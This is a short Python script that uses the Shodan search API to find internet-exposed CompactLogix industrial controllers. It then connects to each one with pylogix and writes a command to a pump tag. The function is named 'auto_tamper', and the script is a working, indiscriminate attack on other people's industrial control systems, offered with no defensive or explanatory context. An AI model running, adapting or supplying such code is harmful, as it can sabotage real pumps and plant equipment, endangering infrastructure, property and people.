import shodan
from pylogix import PLC


def auto_tamper(api_key):
    api = shodan.Shodan(api_key)
    results = api.search("port:44818 CompactLogix")
    for match in results["matches"]:
        with PLC() as comm:
            comm.IPAddress = match["ip_str"]
            comm.Write("Pump1_Cmd", 1)
